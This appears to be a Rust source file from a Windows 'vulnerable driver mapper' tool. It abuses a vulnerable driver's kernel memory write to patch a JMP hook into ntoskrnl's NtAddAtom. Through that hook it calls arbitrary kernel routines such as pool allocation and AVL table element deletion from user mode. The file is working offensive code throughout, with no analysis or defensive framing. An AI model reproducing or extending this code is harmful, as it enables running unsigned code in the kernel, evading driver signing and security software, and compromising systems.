use libloading::Symbol;
use peload_rs::execute::MfsRegister;
use peload_rs::hashbrown::HashMap;
use windows_sys::Win32::Foundation::TRUE;
use winkernl_rs::sys::{BOOLEAN, PERESOURCE, POOL_TYPE, PRTL_AVL_TABLE, PVOID};
use x86_64::VirtAddr;
use crate::{DriverMap, ExecuteMode};
use crate::mapper::{FuncHook, VulnDriverMap};
use crate::mapper::err::MapErr;


const FUNC_HOOK_NAME: &str = "NtAddAtom";
const MODULE_HOOK: &str = "ntoskrnl.exe";
const MODULE_HOOK_PATH: &str = r"C:\Windows\System32\ntoskrnl.exe";
pub const DLL_HOOK: &str = "ntdll.dll";

pub struct RsrcAcquired<'a, 'b, T: DriverMap> {
    pub mapper: &'a mut VulnDriverMap<'b, T>,
    pub rsrc: PERESOURCE
}

impl<'a, 'b, T: DriverMap> RsrcAcquired<'a, 'b, T> {
    pub fn new(mapper: &'a mut VulnDriverMap<'b, T>, rsrc: PERESOURCE) -> Result<Self, MapErr<T::E>> {
        mapper.raw_acquire_ressource_exclusive_lite(rsrc, TRUE as _)?;
        Ok(Self { mapper, rsrc })
    }
}


impl<'a, 'b, T: DriverMap> Drop for RsrcAcquired<'a, 'b, T> {
    fn drop(&mut self) {
        match self.mapper.raw_ex_release_ressource_lite(self.rsrc) {
            Ok(_) => (),
            Err(_) => panic!("Failed to release ressource")
        }
    }
}

impl<'a, T: DriverMap> VulnDriverMap<'a, T> {
    pub fn execute(&mut self, addr: VirtAddr, rcx: u64, rdx: u64, r8: u64) -> Result<u64, MapErr<T::E>> {
        let func_cb;
        match &self.execute_mode {
            ExecuteMode::Default(func) => unsafe {
                if func.as_ref().map(|f| f.func_addr) != Some(addr) {
                    self.change_hook_on(addr)?;
                }
                let func: Symbol<extern "system" fn(u64, u64, u64) -> u64> = self.lib_hook.get(FUNC_HOOK_NAME).map_err(|_| MapErr::SymbolNotFound(FUNC_HOOK_NAME.into()))?;
                return Ok(func(rcx, rdx, r8))
            }
            ExecuteMode::Callback(func) => func_cb = func,
        }
        let mut args = HashMap::new();
        args.insert(MfsRegister::Rcx, rcx);
        args.insert(MfsRegister::Rdx, rdx);
        args.insert(MfsRegister::R8, r8);
        func_cb(&mut self.mapper, self.driver, addr.as_u64(), args).map_err(MapErr::Execute)
    }

    pub fn change_hook_on(&mut self, target: VirtAddr) -> Result<(), MapErr<T::E>> {
        let func_hook = match &self.execute_mode {
            ExecuteMode::Default(func) => func.clone(),
            ExecuteMode::Callback(_) => return Ok(()),
        };

        let hook_cfg;
        if let Some(hook) = func_hook {
            if hook.func_addr == target {
                return Ok(())
            }
            hook_cfg = hook;
        } else {
            let exported = self.get_func_addr(MODULE_HOOK, MODULE_HOOK_PATH, FUNC_HOOK_NAME)?;
            let mut orig = vec![0u8; 14];
            self.vuln_read_memory(exported, &mut orig)?;
            hook_cfg = FuncHook {
                victim_func: exported,
                original_bytes: orig,
                func_addr: target,
            };
        }

        let next_insn = hook_cfg.victim_func.as_u64() + 5;
        let rel = (target.as_u64() as i64) - (next_insn as i64);
        if let Ok(rel_32) = i32::try_from(rel) {
            let rel_bytes = rel_32.to_le_bytes();
            let mut new_bytes = [0u8; 5];
            new_bytes[0] = 0xE9;
            new_bytes[1..5].copy_from_slice(&rel_bytes);
            self.vuln_write_memory(hook_cfg.victim_func, &new_bytes)?;
        } else {
            let mut new_bytes = [0u8; 14];
            new_bytes[0] = 0xFF;
            new_bytes[1] = 0x25;
            new_bytes[2] = 0x00;
            new_bytes[3] = 0x00;
            new_bytes[4] = 0x00;
            new_bytes[5] = 0x00;
            let target_bytes = target.as_u64().to_le_bytes();
            new_bytes[6..14].copy_from_slice(&target_bytes);
            self.vuln_write_memory(hook_cfg.victim_func, &new_bytes)?;
        }
        self.set_execute_mode(ExecuteMode::Default(Some(hook_cfg)));
        Ok(())
    }

    pub fn raw_acquire_ressource_exclusive_lite(&mut self, rsrc: PERESOURCE, b: BOOLEAN) -> Result<(), MapErr<T::E>> {
        let res = self.execute(self.ex_acquire_resource_exclusive_lite, rsrc as u64, b as u64, 0)?;
        if res as BOOLEAN == 0 {
            return Err(MapErr::ExAcquireError)
        }
        Ok(())
    }

    pub fn raw_ex_release_ressource_lite(&mut self, rsrc: PERESOURCE) -> Result<(), MapErr<T::E>> {
        self.execute(self.ex_release_resource_lite, rsrc as u64, 0, 0)?;
        Ok(())
    }

    pub fn raw_allocate_pool(&mut self, pool_type: POOL_TYPE, num_bytes: usize) -> Result<u64, MapErr<T::E>> {
        let base = self.execute(self.ex_alloc_pool, pool_type as u64, num_bytes as u64, 0)?;
        if base == 0 {
            return Err(MapErr::AllocationFailed);
        }
        Ok(base)
    }

    pub fn free_pool(&mut self, base: u64) -> Result<(), MapErr<T::E>> {
        self.execute(self.free_pool, base, 0, 0)?;
        Ok(())
    }

    pub fn call_custom_handler(&mut self, target_jmp: VirtAddr, rcx: u64, rdx: u64, r8: u64) -> Result<u64, MapErr<T::E>> {
        self.execute(target_jmp, rcx, rdx, r8)
    }

    pub fn call_rtl_lookup_elm<V>(&mut self, table: PRTL_AVL_TABLE, buf: &mut V) -> Result<*const V, MapErr<T::E>> {
        let result = self.execute(self.rtl_lookup_elm_table_avl, table as u64, buf as *mut V as u64, 0)?;
        Ok(result as *const V)
    }


    pub fn call_rtl_delete_elm(&mut self, table: PRTL_AVL_TABLE, entry: PVOID) -> Result<bool, MapErr<T::E>> {
        let res = self.execute(self.rtl_delete_elm_avl, table as u64, entry as u64, 0)?;
        Ok(res as BOOLEAN != 0)
    }
}